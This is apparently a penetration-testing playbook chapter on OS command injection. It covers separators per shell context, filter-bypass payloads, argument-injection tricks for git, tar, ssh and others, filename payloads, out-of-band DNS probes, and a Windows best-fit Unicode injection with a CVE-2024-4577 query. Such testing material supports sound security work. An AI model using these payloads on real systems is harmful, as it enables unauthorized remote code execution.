# 02 — OS command injection

## Detect (safe) — `bin/cmdi-probe`
Time-based with proportional confirmation (S then 2·S, plain value stays fast) → near-zero false positives.
Blind & no timing (async jobs, queues): `--oob` → `nslookup <token>` variants; check `bin/oob hits`.

## Contexts and separators
| context | try |
|---|---|
| bare argument `ping -c1 INPUT` | `;cmd;` `\|cmd` `&&cmd` `\|\|cmd` `$(cmd)` `` `cmd` `` newline `%0a` |
| inside double quotes `"INPUT"` | `";cmd;"` `$(cmd)` `` `cmd` `` (substitution works inside "") |
| inside single quotes `'INPUT'` | `';cmd;'` (only break-out works) |
| Windows cmd | `&cmd&` `\|cmd` `"&cmd&"`; time: `ping -n 6 127.0.0.1`; OOB: `nslookup token.oob` |
| PowerShell | `;cmd` `$(cmd)`; time: `Start-Sleep 5` |
| argument injection (no shell, but argv) | options: `--output=`, `-o`, `--upload-pack=`, `-exec`, `--checkpoint-action` (tar), `-oProxyCommand` (ssh), curl `-K`/`-o` |

## Filter bypasses
- Spaces blocked: `${IFS}` `$IFS$9` `{sleep,5}` `<` redirection (`cat</etc/hostname`), `%09` tab.
- Keywords blocked: `sl''eep`, `sl""eep`, `s\leep`, `$(printf 'sl''eep')`, `/???/sl??p 5`, `${PATH:0:1}` for `/`.
- Length limits: `sleep 5` is short; for OOB use a short oob domain.
- Newline is often forgotten: `%0a` / `%0d%0a`.
- Character allowlists for hosts/IPs: try argument injection instead (`-c 6` → no; `--help` change of output shows argv control).

## Argument injection classics (no shell needed)
- `git clone`/`ls-remote`: `--upload-pack=sleep 5`, `ext::sh -c sleep% 5` (ext transport often disabled), `-c core.sshCommand=`.
- `tar`: `--checkpoint=1 --checkpoint-action=exec=sleep 5`.
- `curl`/`wget` wrappers: `-o` write a file (impact = file write; stop and report), `--use-askpass`.
- `ssh`: `-oProxyCommand=sleep 5`.
- `zip`: `-T -TT 'sleep 5 #'`. `find`: `-exec sleep 5 ;`. `sendmail`: `-X/path` (log write).
- ImageMagick `convert` with attacker filename: `|sleep 5` pipe coder (old), `msl:`/`text:@` coders.

## Proof
Time-based + OOB DNS is enough to report as "RCE (blind)". Showing `id`/`hostname` output needs a checkpoint
(chapter 08). Never read files, never write files, never chain to a shell.

## Where command injection hides in 2020s apps
- "Network tools": ping/traceroute/nslookup/whois/port-check/SMTP-test/"test connection" in admin panels, routers,
  NAS, IoT dashboards, monitoring (most common in appliances and internal tools on forgotten subdomains).
- Converters invoked by CLI: ImageMagick/GraphicsMagick (`convert` with user filename/options), ffmpeg (`-i` user URL),
  wkhtmltopdf/Chrome (`--` options from user settings), LibreOffice `soffice --convert-to`, pandoc, exiftool,
  ghostscript, `zip`/`tar`/`7z` for archive exports, `git` for repo import/mirror, `openssl` for cert upload/CSR tools.
- Filenames: the uploaded file's NAME reaches a shell (`convert "$name"`) → name payloads `a$(sleep 5).png`,
  `a;sleep 5;.png`, `` a`sleep 5`.png ``.
- Email features: `mail`/`sendmail` with user From/To (`-X`/`-O` options), Exim/Postfix wrappers.
- DevOps/CI: build "parameters", branch names, commit messages passed to shell steps; webhook "custom command".
- Backup/restore/export with user-chosen names or paths.
- Headers logged into a shell pipeline (rare; X-Forwarded-For into `host`/`geoip` lookups).

## Shell specifics that matter
- `sh -c` (dash) vs bash: `{a,b}` brace expansion and `$'\x20'` work only in bash; `${IFS}` works in both.
- Output not shown → time (`sleep`), OOB (`nslookup`/`dig`/`curl`/`wget` to `bin/oob url`), or redirection into a
  file under the web root (**file write → checkpoint; usually unnecessary**).
- Windows: `cmd.exe /c` — separators `&` `&&` `|` `||`, NO `;`; `%0a` doesn't separate; quoting with `^` escape;
  time = `ping -n 6 127.0.0.1` (≈5 s); OOB = `nslookup token.oob`; PowerShell context = `;` works, `$(...)`.
- Argument-only (no shell, `execve` with argv array): separators do nothing → only **argument injection** (option
  smuggling) works. A param starting with `-` changing behaviour/errors is the tell.

## WorstFit — Windows "Best-Fit" argument injection (Orange Tsai & splitline, Black Hat EU 2024)
On Windows hosts whose ANSI code page isn't UTF-8 (125x/874 Western/Thai, 932 JP, 936 CN, 949 KR, 950 TW), programs
using the ANSI entry point (`main`, `GetCommandLineA`, `getenv`) map Unicode to "closest" ASCII **after** the app
escaped the argument:
- `＂` U+FF02 → `"` (quote) — escape a quoted argument: PHP `escapeshellarg` + `system("wget.exe -q " . arg)` with
  `＂ --use-askpass=calc ＂` injects options. Same class hits Python `subprocess` (list2cmdline), Node, Rust on Windows.
- `＼` U+FF3C / `¥` U+00A5 (cp932) / `₩` U+20A9 (cp949) → `\` — eats the escaping backslash.
- Soft hyphen U+00AD → `-` — PHP-CGI CVE-2024-4577 (`?%ADd+allow_url_include%3d1+...` style option injection; fixed in
  PHP 8.1.29/8.2.20/8.3.8). Detection safe-check: `?%ADs` returns PHP SOURCE (`-s` flag) on vulnerable php-cgi.
- Affected by the article: php-cgi (CVE-2024-4577), svn.exe (CVE-2024-45720), p4.exe (CVE-2024-8067), Excel
  (CVE-2024-49026); not fixed at publication: curl, tar.exe, Perl, psql, wkhtmltopdf (EOL), wget (no reply).
Test only with harmless options whose effect is visible (e.g. a `--version`/`--help`-type flag changes output).

## Proportional-time checklist (what makes `cmdi-probe` hits reportable)
S and 2·S delays both observed, plain value fast, repeated once later with same result. Note network jitter (baseline
median). For async processors, delays don't show — use OOB.
